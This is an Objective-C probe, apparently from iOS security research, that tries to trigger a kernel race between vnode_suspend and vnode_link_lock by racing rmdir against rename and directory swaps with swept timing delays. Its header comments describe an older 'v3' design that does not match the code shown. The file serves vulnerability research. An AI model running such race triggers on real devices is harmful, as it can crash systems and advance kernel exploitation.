// ProbeVNLink.m
//
// vnode_link_lock / vnode_suspend protocol probe - CVE-2026-132409 candidate
// (iOS 27.3 VFS rework: VL_SUSPENDED wait in vnode_link_lock, stricter
//  vnode_suspend returning EBUSY, vnode_drain_with_timeout, v_owner handling).
//
// Old (27.0.1 / 27.2) code in rmdir_remove_orphaned_appleDouble() inlines
// vnode_suspend() as:
//
//     if (unlocked v_lflag & VL_SUSPENDED) -> *restart_flag=1; return EBUSY;
//     spin_lock(v_lock);
//     if (v_owner == NULL) { v_lflag |= VL_SUSPENDED; v_owner = current; }
//     unlock;
//     return 0;            <-- when v_owner != NULL it silently returns SUCCESS
//
// Two threads calling rmdir(2) on the SAME directory (only "._*" entries, so
// both first get ENOTEMPTY) can both pass the unlocked VL_SUSPENDED check:
// thread A sets v_owner=A; thread B then sees v_owner != NULL, skips setting
// VL_SUSPENDED, yet still returns 0 and runs VNOP_OPEN / VNOP_READDIR /
// unlink1("._*") / VNOP_CLOSE + retry VNOP_RMDIR concurrently WITHOUT holding
// the suspension. 27.3 makes vnode_suspend return EBUSY(0x10) on
// VL_SUSPENDED|VL_DRAIN|VL_TERMINATE or v_owner != NULL (caller sets
// restart_flag and retries after tsleep("rm AD",1)), and makes
// vnode_link_lock sleep on &vp->v_iocount ("vnode_link_lock_suspended") while
// VL_SUSPENDED is set (and vnode_suspend waits on VE_LINKCHANGE).
//
// ProbeVNLink()      : safe, single-threaded capability check.
// ProbeVNLinkRace()  : risky, v3.
//   Phase 0 (control): 6 threads concurrently rmdir() an EMPTY directory.
//                      Checks whether APFS ever returns 0 to >=2 callers on its
//                      own (idempotent re-rmdir); expected multi-ok = 0.
//   Phase 1 (control): 6 threads concurrently rmdir() a directory containing a
//                      normal file (must all get ENOTEMPTY).
//   Phase 2 (main)   : every epoch rebuilds D with K "._*" files, then releases
//                      8 rmdir(D) workers and 2 rename workers together.
//                      Rename workers do rename(D,D2) then rename(D2,D): this
//                      makes vnode_link_lock(D) race with the orphan-cleanup
//                      vnode_suspend(D) that 27.3 now mutually excludes.
//                      Flags epochs where rmdir() returned 0 for >=2 workers,
//                      or where a rename and an rmdir on the same vnode both
//                      succeeded, or where a rename-back and rmdir both
//                      succeeded. Flags a hang with a watchdog.
//
// Everything happens inside the app's own Documents directory.

#import <Foundation/Foundation.h>
#import <pthread.h>
#import <unistd.h>
#import <fcntl.h>
#import <errno.h>
#import <limits.h>
#import <stdio.h>
#import <string.h>
#import <stdlib.h>
#import <stdatomic.h>
#import <sys/stat.h>
#import <time.h>
#import "ProbeLog.h"
#import "Probes.h"

#ifndef O_UNIQUE
#define O_UNIQUE 0x00002000
#endif
#ifndef ENOTCAPABLE
#define ENOTCAPABLE 93
#endif

// ---- shared helpers -------------------------------------------------------

static double vnl_now(void) {
    struct timespec ts;
    clock_gettime(CLOCK_MONOTONIC, &ts);
    return (double)ts.tv_sec + (double)ts.tv_nsec / 1e9;
}

static int vnl_create(const char *path, size_t bytes) {
    int fd = open(path, O_CREAT | O_RDWR | O_TRUNC, 0600);
    if (fd < 0) return -1;
    if (bytes) {
        char buf[64];
        memset(buf, 'A', sizeof buf);
        size_t off = 0;
        while (off < bytes) {
            size_t n = (bytes - off) < sizeof buf ? (bytes - off) : sizeof buf;
            if (write(fd, buf, n) != (ssize_t)n) break;
            off += n;
        }
    }
    close(fd);
    return 0;
}

static int vnl_fill_orphans(const char *dir, int count) {
    char p[PATH_MAX];
    for (int i = 0; i < count; i++) {
        snprintf(p, sizeof p, "%s/._f%03d", dir, i);
        if (vnl_create(p, 1) != 0) return -1;
    }
    return 0;
}

static void vnl_wipe_orphans(const char *dir, int count) {
    char p[PATH_MAX];
    for (int i = 0; i < count; i++) {
        snprintf(p, sizeof p, "%s/._f%03d", dir, i);
        unlink(p);
    }
    rmdir(dir);
}

// ---- safe capability probe ------------------------------------------------

void ProbeVNLink(void) {
    NSArray *docs = NSSearchPathForDirectoriesInDomains(NSDocumentDirectory, NSUserDomainMask, YES);
    if (!docs.count) { [[ProbeLog shared] log:@"vnlink: no Documents"]; return; }
    NSString *base = [docs[0] stringByAppendingPathComponent:@"vnlink_cap"];
    NSFileManager *fm = [NSFileManager defaultManager];
    [fm removeItemAtPath:base error:nil];
    [fm createDirectoryAtPath:base withIntermediateDirectories:YES attributes:nil error:nil];

    const char *b = base.UTF8String;
    char dirA[PATH_MAX], dirB[PATH_MAX], dirC[PATH_MAX], fileF[PATH_MAX];
    snprintf(dirA, sizeof dirA, "%s/ad", b);
    snprintf(dirB, sizeof dirB, "%s/ctl", b);
    snprintf(dirC, sizeof dirC, "%s/uq", b);
    snprintf(fileF, sizeof fileF, "%s/f", b);

    // --- A: rmdir on a dir containing only "._*" files (orphan appleDouble cleanup)
    mkdir(dirA, 0700);
    vnl_fill_orphans(dirA, 4);
    errno = 0;
    double t0 = vnl_now();
    int rA = rmdir(dirA);
    double dtA = (vnl_now() - t0) * 1e6;
    int eA = errno;
    BOOL existsA = (access(dirA, F_OK) == 0);
    [[ProbeLog shared] log:@"vnlink: A orphan-rmdir -> ret=%d errno=%d(%s) exists=%d  (%.0f us)",
        rA, eA, strerror(eA), existsA ? 1 : 0, dtA];
    if (rA == 0 && !existsA) {
        [[ProbeLog shared] log:@"vnlink: A PATH HIT - orphan appleDouble cleanup ran (vnode_suspend + unlink1 + retry rmdir)"];
    } else if (eA == ENOTEMPTY) {
        [[ProbeLog shared] log:@"vnlink: A NOT HIT - rmdir returned ENOTEMPTY, appleDouble cleanup did not remove the files on this volume"];
    } else {
        [[ProbeLog shared] log:@"vnlink: A unexpected result - inspect before racing"];
    }
    if (existsA) vnl_wipe_orphans(dirA, 4);

    // --- B: control - normal file, rmdir must stay ENOTEMPTY
    mkdir(dirB, 0700);
    char nb[PATH_MAX];
    snprintf(nb, sizeof nb, "%s/normal.txt", dirB);
    vnl_create(nb, 1);
    errno = 0;
    int rB = rmdir(dirB);
    int eB = errno;
    [[ProbeLog shared] log:@"vnlink: B control-rmdir(normal file) -> ret=%d errno=%d(%s) (expect -1/66)",
        rB, eB, strerror(eB)];
    unlink(nb); rmdir(dirB);

    // --- C: O_UNIQUE capability on the directory
    mkdir(dirC, 0700);
    errno = 0;
    int fdC = open(dirC, O_RDONLY | O_UNIQUE);
    int eC = errno;
    if (fdC >= 0) {
        [[ProbeLog shared] log:@"vnlink: C open(dir, O_UNIQUE) -> fd=%d (vnode_hasmultipath EARLY-OUT for VDIR; dir link_lock not reached by this route)", fdC];
        close(fdC);
    } else {
        [[ProbeLog shared] log:@"vnlink: C open(dir, O_UNIQUE) -> -1 errno=%d(%s)%s",
            eC, strerror(eC), eC == ENOTCAPABLE ? "  [ENOTCAPABLE = vnode_hasmultipath reached vnode_link_lock on the dir]" : ""];
    }
    rmdir(dirC);

    // --- D: O_UNIQUE on a regular file (always goes through vnode_link_lock)
    vnl_create(fileF, 1);
    errno = 0;
    int fdD = open(fileF, O_RDONLY | O_UNIQUE);
    int eD = errno;
    [[ProbeLog shared] log:@"vnlink: D open(file, O_UNIQUE) -> %s errno=%d(%s) (regular file: hasmultipath always takes vnode_link_lock)",
        fdD >= 0 ? "ok" : "-1", eD, strerror(eD)];
    if (fdD >= 0) close(fdD);

    [fm removeItemAtPath:base error:nil];
    [[ProbeLog shared] log:@"vnlink: capability done"];
}

// ---- risky v4 probe: vnode_suspend vs vnode_link_lock stress ---------------

#ifndef RENAME_SWAP
#define RENAME_SWAP 0x00000002
#endif

#define V4_ORPHANS        16
#define V4_DELAY_COUNT    14
static const int v4_delays_us[V4_DELAY_COUNT] = {
    0, 5, 10, 15, 20, 30, 40, 50, 65, 80, 100, 130, 160, 200
};

#define V4A_WORKERS       16
#define V4A_ORPHANS       4
#define V4A_SECS          8.0
#define V4B_SECS          14.0
#define V4C_SECS          10.0
#define V4_DONE_TIMEOUT   2.0

static char g_v4_dir[PATH_MAX];
static char g_v4_dir2[PATH_MAX];
static char g_v4_dirE[PATH_MAX];

static atomic_int g_v4_stop;
static atomic_int g_v4_go;
static atomic_int g_v4_done;
static atomic_int g_v4_delay_us;
static atomic_int g_v4_rc;

static atomic_int g_v4_rm_ok;
static atomic_int g_v4_rm_enotempty;
static atomic_int g_v4_rm_ebusy;
static atomic_int g_v4_rm_enoent;
static atomic_int g_v4_rm_other;

static atomic_int g_v4_ren_ok;
static atomic_int g_v4_ren_enoent;
static atomic_int g_v4_ren_other;

static atomic_int g_v4_swap_ok;
static atomic_int g_v4_swap_enoent;
static atomic_int g_v4_swap_other;

static void v4_reset_sync(void) {
    atomic_store(&g_v4_stop, 0);
    atomic_store(&g_v4_go, 0);
    atomic_store(&g_v4_done, 0);
    atomic_store(&g_v4_delay_us, 0);
    atomic_store(&g_v4_rc, 0);
}

static void v4_reset_epoch_counters(void) {
    atomic_store(&g_v4_rm_ok, 0);
    atomic_store(&g_v4_rm_enotempty, 0);
    atomic_store(&g_v4_rm_ebusy, 0);
    atomic_store(&g_v4_rm_enoent, 0);
    atomic_store(&g_v4_rm_other, 0);
    atomic_store(&g_v4_ren_ok, 0);
    atomic_store(&g_v4_ren_enoent, 0);
    atomic_store(&g_v4_ren_other, 0);
    atomic_store(&g_v4_swap_ok, 0);
    atomic_store(&g_v4_swap_enoent, 0);
    atomic_store(&g_v4_swap_other, 0);
}

static void v4_busy_wait_us(int us) {
    if (us <= 0) return;
    double end = vnl_now() + (double)us / 1e6;
    while (vnl_now() < end) { }
}

static void *v4_rmdir_worker(void *arg) {
    (void)arg;
    int last = 0;
    for (;;) {
        int g = atomic_load(&g_v4_go);
        if (g == last) {
            if (atomic_load(&g_v4_stop)) break;
            usleep(30);
            continue;
        }
        last = g;
        int d = atomic_load(&g_v4_delay_us);
        if (d > 0) v4_busy_wait_us(d);
        errno = 0;
        int rr = rmdir(g_v4_dir);
        int ee = errno;
        if (rr == 0) {
            atomic_fetch_add(&g_v4_rm_ok, 1);
        } else if (ee == ENOTEMPTY) {
            atomic_fetch_add(&g_v4_rm_enotempty, 1);
        } else if (ee == EBUSY) {
            atomic_fetch_add(&g_v4_rm_ebusy, 1);
        } else if (ee == ENOENT) {
            atomic_fetch_add(&g_v4_rm_enoent, 1);
        } else {
            atomic_fetch_add(&g_v4_rm_other, 1);
            atomic_store(&g_v4_rc, ee);
        }
        atomic_fetch_add(&g_v4_done, 1);
    }
    return NULL;
}

static void *v4_rename_fwd_worker(void *arg) {
    (void)arg;
    int last = 0;
    for (;;) {
        int g = atomic_load(&g_v4_go);
        if (g == last) {
            if (atomic_load(&g_v4_stop)) break;
            usleep(30);
            continue;
        }
        last = g;
        errno = 0;
        int rr = rename(g_v4_dir, g_v4_dir2);
        int ee = errno;
        if (rr == 0) {
            atomic_fetch_add(&g_v4_ren_ok, 1);
        } else if (ee == ENOENT) {
            atomic_fetch_add(&g_v4_ren_enoent, 1);
        } else {
            atomic_fetch_add(&g_v4_ren_other, 1);
            atomic_store(&g_v4_rc, ee);
        }
        atomic_fetch_add(&g_v4_done, 1);
    }
    return NULL;
}

static void *v4_swap_worker(void *arg) {
    (void)arg;
    int last = 0;
    for (;;) {
        int g = atomic_load(&g_v4_go);
        if (g == last) {
            if (atomic_load(&g_v4_stop)) break;
            usleep(30);
            continue;
        }
        last = g;
        errno = 0;
        int rr = renamex_np(g_v4_dir, g_v4_dirE, RENAME_SWAP);
        int ee = errno;
        if (rr == 0) {
            atomic_fetch_add(&g_v4_swap_ok, 1);
        } else if (ee == ENOENT) {
            atomic_fetch_add(&g_v4_swap_enoent, 1);
        } else {
            atomic_fetch_add(&g_v4_swap_other, 1);
            atomic_store(&g_v4_rc, ee);
        }
        atomic_fetch_add(&g_v4_done, 1);
    }
    return NULL;
}

void ProbeVNLinkRace(void) {
    NSArray *docs = NSSearchPathForDirectoriesInDomains(NSDocumentDirectory, NSUserDomainMask, YES);
    if (!docs.count) { [[ProbeLog shared] log:@"vnrace4: no Documents"]; return; }
    NSString *base = [docs[0] stringByAppendingPathComponent:@"vnlink_race4"];
    NSFileManager *fm = [NSFileManager defaultManager];
    [fm removeItemAtPath:base error:nil];
    [fm createDirectoryAtPath:base withIntermediateDirectories:YES attributes:nil error:nil];

    snprintf(g_v4_dir, sizeof g_v4_dir, "%s/d", base.UTF8String);
    snprintf(g_v4_dir2, sizeof g_v4_dir2, "%s/d2", base.UTF8String);
    snprintf(g_v4_dirE, sizeof g_v4_dirE, "%s/e", base.UTF8String);

    [[ProbeLog shared] log:@"vnrace4: start (v4) vnode_suspend vs vnode_link_lock"];

    // ================= Phase A: double-suspend stress ========================
    // 16 rmdir workers on the same orphan dir; no rename.  Only for crash/panic
    // pressure (multi-ok alone is not a bug oracle - empty-dir control showed
    // concurrent rmdir can return 0 repeatedly on APFS).
    {
        [[ProbeLog shared] log:@"vnrace4: phaseA double-suspend stress workers=%d orphans=%d max=%.0fs",
            V4A_WORKERS, V4A_ORPHANS, V4A_SECS];
        v4_reset_sync();
        v4_reset_epoch_counters();
        pthread_t th[V4A_WORKERS];
        int started = 0;
        for (int i = 0; i < V4A_WORKERS; i++) {
            if (pthread_create(&th[i], NULL, v4_rmdir_worker, NULL) == 0) started++;
        }
        int epoch = 0, aborted = 0, multi = 0, stall = 0;
        long tot_ok = 0, tot_no = 0, tot_ne = 0, tot_eb = 0, tot_ot = 0;
        int logged_multi = 0;
        double t0 = vnl_now(), tlast = t0;
        while (started > 0) {
            double now = vnl_now();
            if (now - t0 >= V4A_SECS) break;
            vnl_wipe_orphans(g_v4_dir, V4A_ORPHANS);
            vnl_wipe_orphans(g_v4_dir2, V4_ORPHANS);
            mkdir(g_v4_dir, 0700);
            vnl_fill_orphans(g_v4_dir, V4A_ORPHANS);
            v4_reset_epoch_counters();
            atomic_store(&g_v4_delay_us, 0);
            atomic_store(&g_v4_done, 0);
            epoch++;
            double tg = vnl_now();
            atomic_store(&g_v4_go, epoch);
            while (atomic_load(&g_v4_done) < started && (vnl_now() - tg) < V4_DONE_TIMEOUT) usleep(100);
            double dur = (vnl_now() - tg) * 1e6;
            if (atomic_load(&g_v4_done) < started) {
                [[ProbeLog shared] log:@"vnrace4: phaseA STALL epoch=%d done=%d/%d after %.1fs",
                    epoch, atomic_load(&g_v4_done), started, V4_DONE_TIMEOUT];
                stall = 1; aborted = 1; break;
            }
            int ok = atomic_load(&g_v4_rm_ok);
            int no = atomic_load(&g_v4_rm_enoent);
            int ne = atomic_load(&g_v4_rm_enotempty);
            int eb = atomic_load(&g_v4_rm_ebusy);
            int ot = atomic_load(&g_v4_rm_other);
            tot_ok += ok; tot_no += no; tot_ne += ne; tot_eb += eb; tot_ot += ot;
            if (ok >= 2) {
                multi++;
                if (logged_multi < 10) {
                    logged_multi++;
                    [[ProbeLog shared] log:@"vnrace4: phaseA MULTI-RMDIR-OK epoch=%d ok=%d enoent=%d ne=%d eb=%d ot=%d dur=%.0fus",
                        epoch, ok, no, ne, eb, ot, dur];
                }
            }
            vnl_wipe_orphans(g_v4_dir, V4A_ORPHANS);
            vnl_wipe_orphans(g_v4_dir2, V4_ORPHANS);
            double tl = vnl_now();
            if (tl - tlast >= 5.0) {
                tlast = tl;
                [[ProbeLog shared] log:@"vnrace4: phaseA t=%.0fs epoch=%d multi=%d tot{ok=%ld,enoent=%ld,ne=%ld,eb=%ld,ot=%ld}",
                    tl - t0, epoch, multi, tot_ok, tot_no, tot_ne, tot_eb, tot_ot];
            }
        }
        atomic_store(&g_v4_stop, 1);
        if (!aborted) {
            for (int i = 0; i < started; i++) pthread_join(th[i], NULL);
        } else {
            [[ProbeLog shared] log:@"vnrace4: phaseA stall path - not joining stuck threads"];
        }
        [[ProbeLog shared] log:@"vnrace4: phaseA done epochs=%d multi=%d tot{ok=%ld,enoent=%ld,ne=%ld,eb=%ld,ot=%ld} stalled=%d",
            epoch, multi, tot_ok, tot_no, tot_ne, tot_eb, tot_ot, stall];
    }

    // ================= Phase B: 1 rmdir vs 1 rename(D->D2), delay sweep ======
    // No rename-back.  Serial outcomes: either rmdir wins (rename ENOENT) or
    // rename wins (rmdir ENOENT).  Both returning 0 is anomalous.
    // Rename worker starts at go; rmdir worker busy-waits delay[epoch%14] us.
    {
        [[ProbeLog shared] log:@"vnrace4: phaseB 1 rmdir vs 1 rename(D->D2) delay-sweep orphans=%d max=%.0fs",
            V4_ORPHANS, V4B_SECS];
        v4_reset_sync();
        v4_reset_epoch_counters();
        pthread_t rth, nth;
        int rs = (pthread_create(&rth, NULL, v4_rmdir_worker, NULL) == 0);
        int ns = (pthread_create(&nth, NULL, v4_rename_fwd_worker, NULL) == 0);
        int total = rs + ns;
        int epoch = 0, aborted = 0, stall = 0;
        int both_ok = 0, multi_rm = 0, rm_wins = 0, ren_wins = 0, neither = 0;
        int logged_both = 0;
        long tot_rm_ok = 0, tot_rm_no = 0, tot_rm_ne = 0, tot_rm_eb = 0, tot_rm_ot = 0;
        long tot_ren_ok = 0, tot_ren_no = 0, tot_ren_ot = 0;
        int d_epochs[V4_DELAY_COUNT] = {0}, d_rm[V4_DELAY_COUNT] = {0},
            d_ren[V4_DELAY_COUNT] = {0}, d_both[V4_DELAY_COUNT] = {0};
        double t0 = vnl_now(), tlast = t0;
        double sum_dur = 0.0; long dur_n = 0;
        while (total > 0) {
            double now = vnl_now();
            if (now - t0 >= V4B_SECS) break;
            vnl_wipe_orphans(g_v4_dir, V4_ORPHANS);
            vnl_wipe_orphans(g_v4_dir2, V4_ORPHANS);
            mkdir(g_v4_dir, 0700);
            vnl_fill_orphans(g_v4_dir, V4_ORPHANS);
            v4_reset_epoch_counters();
            int di = epoch % V4_DELAY_COUNT;
            int delay = v4_delays_us[di];
            atomic_store(&g_v4_delay_us, delay);
            atomic_store(&g_v4_done, 0);
            epoch++;
            double tg = vnl_now();
            atomic_store(&g_v4_go, epoch);
            while (atomic_load(&g_v4_done) < total && (vnl_now() - tg) < V4_DONE_TIMEOUT) usleep(100);
            double dur = (vnl_now() - tg) * 1e6;
            if (atomic_load(&g_v4_done) < total) {
                [[ProbeLog shared] log:@"vnrace4: phaseB STALL epoch=%d done=%d/%d delay=%dus after %.1fs",
                    epoch, atomic_load(&g_v4_done), total, delay, V4_DONE_TIMEOUT];
                stall = 1; aborted = 1; break;
            }
            sum_dur += dur; dur_n++;
            int rmo = atomic_load(&g_v4_rm_ok);
            int rmno = atomic_load(&g_v4_rm_enoent);
            int rmne = atomic_load(&g_v4_rm_enotempty);
            int rmeb = atomic_load(&g_v4_rm_ebusy);
            int rmot = atomic_load(&g_v4_rm_other);
            int rnok = atomic_load(&g_v4_ren_ok);
            int rnno = atomic_load(&g_v4_ren_enoent);
            int rnot = atomic_load(&g_v4_ren_other);
            int rcerr = atomic_load(&g_v4_rc);
            tot_rm_ok += rmo; tot_rm_no += rmno; tot_rm_ne += rmne; tot_rm_eb += rmeb; tot_rm_ot += rmot;
            tot_ren_ok += rnok; tot_ren_no += rnno; tot_ren_ot += rnot;
            d_epochs[di]++;
            if (rmo > 0) d_rm[di] += rmo;
            if (rnok > 0) d_ren[di] += rnok;
            if (rmo >= 2) multi_rm++;
            if (rmo >= 1 && rnok >= 1) {
                both_ok++; d_both[di]++;
                if (logged_both < 20) {
                    logged_both++;
                    [[ProbeLog shared] log:@"vnrace4: phaseB BOTH-OK epoch=%d delay=%dus rm_ok=%d rm_eno=%d rm_ne=%d rm_eb=%d rn_ok=%d rn_eno=%d exists{D=%d,D2=%d} dur=%.0fus",
                        epoch, delay, rmo, rmno, rmne, rmeb, rnok, rnno,
                        access(g_v4_dir, F_OK) == 0 ? 1 : 0, access(g_v4_dir2, F_OK) == 0 ? 1 : 0, dur];
                }
            } else if (rmo >= 1 && rnok == 0) {
                rm_wins++;
            } else if (rmo == 0 && rnok >= 1) {
                ren_wins++;
            } else {
                neither++;
            }
            if ((rmot || rnot || rmne || rmeb) && logged_both < 30) {
                logged_both++;
                [[ProbeLog shared] log:@"vnrace4: phaseB UNEXPECTED epoch=%d delay=%dus rm{ok=%d,eno=%d,ne=%d,eb=%d,ot=%d} ren{ok=%d,eno=%d,ot=%d} rc=%d",
                    epoch, delay, rmo, rmno, rmne, rmeb, rmot, rnok, rnno, rnot, rcerr];
            }
            if (epoch <= 4) {
                [[ProbeLog shared] log:@"vnrace4: phaseB sample epoch=%d delay=%dus rm{ok=%d,eno=%d} ren{ok=%d,eno=%d} exists{D=%d,D2=%d} dur=%.0fus",
                    epoch, delay, rmo, rmno, rnok, rnno,
                    access(g_v4_dir, F_OK) == 0 ? 1 : 0, access(g_v4_dir2, F_OK) == 0 ? 1 : 0, dur];
            }
            vnl_wipe_orphans(g_v4_dir, V4_ORPHANS);
            vnl_wipe_orphans(g_v4_dir2, V4_ORPHANS);
            double tl = vnl_now();
            if (tl - tlast >= 5.0) {
                tlast = tl;
                [[ProbeLog shared] log:@"vnrace4: phaseB t=%.0fs epoch=%d rm_wins=%d ren_wins=%d both_ok=%d neither=%d rm_tot{ok=%ld,eno=%ld} ren_tot{ok=%ld,eno=%ld} avg_dur=%.0fus",
                    tl - t0, epoch, rm_wins, ren_wins, both_ok, neither,
                    tot_rm_ok, tot_rm_no, tot_ren_ok, tot_ren_no, dur_n ? sum_dur / dur_n : 0.0];
            }
        }
        atomic_store(&g_v4_stop, 1);
        if (!aborted && total > 0) {
            if (rs) pthread_join(rth, NULL);
            if (ns) pthread_join(nth, NULL);
        } else if (aborted) {
            [[ProbeLog shared] log:@"vnrace4: phaseB stall path - not joining stuck threads"];
        }
        [[ProbeLog shared] log:@"vnrace4: phaseB done epochs=%d rm_wins=%d ren_wins=%d both_ok=%d neither=%d multi_rm=%d stalled=%d tot_rm{ok=%ld,eno=%ld,ne=%ld,eb=%ld,ot=%ld} tot_ren{ok=%ld,eno=%ld,ot=%ld} avg_dur=%.0fus",
            epoch, rm_wins, ren_wins, both_ok, neither, multi_rm, stall,
            tot_rm_ok, tot_rm_no, tot_rm_ne, tot_rm_eb, tot_rm_ot,
            tot_ren_ok, tot_ren_no, tot_ren_ot, dur_n ? sum_dur / dur_n : 0.0];
        for (int i = 0; i < V4_DELAY_COUNT; i++) {
            if (d_epochs[i] || d_rm[i] || d_ren[i] || d_both[i]) {
                [[ProbeLog shared] log:@"vnrace4: phaseB delay=%dus epochs=%d rm_ok=%d ren_ok=%d both=%d",
                    v4_delays_us[i], d_epochs[i], d_rm[i], d_ren[i], d_both[i]];
            }
        }
    }

    // ================= Phase C: 1 rmdir(D) vs 1 renamex swap(D<->E) ==========
    // Both D and E start as orphan dirs.  Swapping names while D is suspended
    // makes A's stale (dvp,"d",vp=D) tuple point at the wrong directory.
    {
        [[ProbeLog shared] log:@"vnrace4: phaseC 1 rmdir(D) vs 1 renamex swap(D<->E) delay-sweep orphans=%d max=%.0fs",
            V4_ORPHANS, V4C_SECS];
        v4_reset_sync();
        v4_reset_epoch_counters();
        pthread_t rth, sth;
        int rs = (pthread_create(&rth, NULL, v4_rmdir_worker, NULL) == 0);
        int ss = (pthread_create(&sth, NULL, v4_swap_worker, NULL) == 0);
        int total = rs + ss;
        int epoch = 0, aborted = 0, stall = 0;
        int both_ok = 0, multi_rm = 0, rm_wins = 0, swap_wins = 0, neither = 0;
        int logged_both = 0, logged_unexp = 0;
        long tot_rm_ok = 0, tot_rm_no = 0, tot_rm_ne = 0, tot_rm_eb = 0, tot_rm_ot = 0;
        long tot_sw_ok = 0, tot_sw_no = 0, tot_sw_ot = 0;
        double t0 = vnl_now(), tlast = t0;
        while (total > 0) {
            double now = vnl_now();
            if (now - t0 >= V4C_SECS) break;
            vnl_wipe_orphans(g_v4_dir, V4_ORPHANS);
            vnl_wipe_orphans(g_v4_dir2, V4_ORPHANS);
            vnl_wipe_orphans(g_v4_dirE, V4_ORPHANS);
            mkdir(g_v4_dir, 0700);
            vnl_fill_orphans(g_v4_dir, V4_ORPHANS);
            mkdir(g_v4_dirE, 0700);
            vnl_fill_orphans(g_v4_dirE, V4_ORPHANS);
            v4_reset_epoch_counters();
            int di = epoch % V4_DELAY_COUNT;
            int delay = v4_delays_us[di];
            atomic_store(&g_v4_delay_us, delay);
            atomic_store(&g_v4_done, 0);
            epoch++;
            double tg = vnl_now();
            atomic_store(&g_v4_go, epoch);
            while (atomic_load(&g_v4_done) < total && (vnl_now() - tg) < V4_DONE_TIMEOUT) usleep(100);
            double dur = (vnl_now() - tg) * 1e6;
            if (atomic_load(&g_v4_done) < total) {
                [[ProbeLog shared] log:@"vnrace4: phaseC STALL epoch=%d done=%d/%d delay=%dus after %.1fs",
                    epoch, atomic_load(&g_v4_done), total, delay, V4_DONE_TIMEOUT];
                stall = 1; aborted = 1; break;
            }
            int rmo = atomic_load(&g_v4_rm_ok);
            int rmno = atomic_load(&g_v4_rm_enoent);
            int rmne = atomic_load(&g_v4_rm_enotempty);
            int rmeb = atomic_load(&g_v4_rm_ebusy);
            int rmot = atomic_load(&g_v4_rm_other);
            int swok = atomic_load(&g_v4_swap_ok);
            int swno = atomic_load(&g_v4_swap_enoent);
            int swot = atomic_load(&g_v4_swap_other);
            int rcerr = atomic_load(&g_v4_rc);
            tot_rm_ok += rmo; tot_rm_no += rmno; tot_rm_ne += rmne; tot_rm_eb += rmeb; tot_rm_ot += rmot;
            tot_sw_ok += swok; tot_sw_no += swno; tot_sw_ot += swot;
            if (rmo >= 2) multi_rm++;
            if (rmo >= 1 && swok >= 1) {
                both_ok++;
                if (logged_both < 15) {
                    logged_both++;
                    [[ProbeLog shared] log:@"vnrace4: phaseC note rmdir+swap epoch=%d delay=%dus rm_ok=%d rm_eno=%d sw_ok=%d sw_eno=%d exists{D=%d,E=%d} dur=%.0fus",
                        epoch, delay, rmo, rmno, swok, swno,
                        access(g_v4_dir, F_OK) == 0 ? 1 : 0, access(g_v4_dirE, F_OK) == 0 ? 1 : 0, dur];
                }
            } else if (rmo >= 1 && swok == 0) {
                rm_wins++;
            } else if (rmo == 0 && swok >= 1) {
                swap_wins++;
            } else {
                neither++;
            }
            if ((rmot || swot || rmne || rmeb) && logged_unexp < 20) {
                logged_unexp++;
                [[ProbeLog shared] log:@"vnrace4: phaseC UNEXPECTED epoch=%d delay=%dus rm{ok=%d,eno=%d,ne=%d,eb=%d,ot=%d} sw{ok=%d,eno=%d,ot=%d} rc=%d",
                    epoch, delay, rmo, rmno, rmne, rmeb, rmot, swok, swno, swot, rcerr];
            }
            vnl_wipe_orphans(g_v4_dir, V4_ORPHANS);
            vnl_wipe_orphans(g_v4_dir2, V4_ORPHANS);
            vnl_wipe_orphans(g_v4_dirE, V4_ORPHANS);
            double tl = vnl_now();
            if (tl - tlast >= 5.0) {
                tlast = tl;
                [[ProbeLog shared] log:@"vnrace4: phaseC t=%.0fs epoch=%d rm_wins=%d swap_wins=%d both=%d neither=%d rm_tot{ok=%ld,eno=%ld} sw_tot{ok=%ld,eno=%ld}",
                    tl - t0, epoch, rm_wins, swap_wins, both_ok, neither,
                    tot_rm_ok, tot_rm_no, tot_sw_ok, tot_sw_no];
            }
        }
        atomic_store(&g_v4_stop, 1);
        if (!aborted && total > 0) {
            if (rs) pthread_join(rth, NULL);
            if (ss) pthread_join(sth, NULL);
        } else if (aborted) {
            [[ProbeLog shared] log:@"vnrace4: phaseC stall path - not joining stuck threads"];
        }
        [[ProbeLog shared] log:@"vnrace4: phaseC done epochs=%d rm_wins=%d swap_wins=%d both=%d neither=%d multi_rm=%d stalled=%d tot_rm{ok=%ld,eno=%ld,ne=%ld,eb=%ld,ot=%ld} tot_sw{ok=%ld,eno=%ld,ot=%ld}",
            epoch, rm_wins, swap_wins, both_ok, neither, multi_rm, stall,
            tot_rm_ok, tot_rm_no, tot_rm_ne, tot_rm_eb, tot_rm_ot,
            tot_sw_ok, tot_sw_no, tot_sw_ot];
    }

    [fm removeItemAtPath:base error:nil];
}
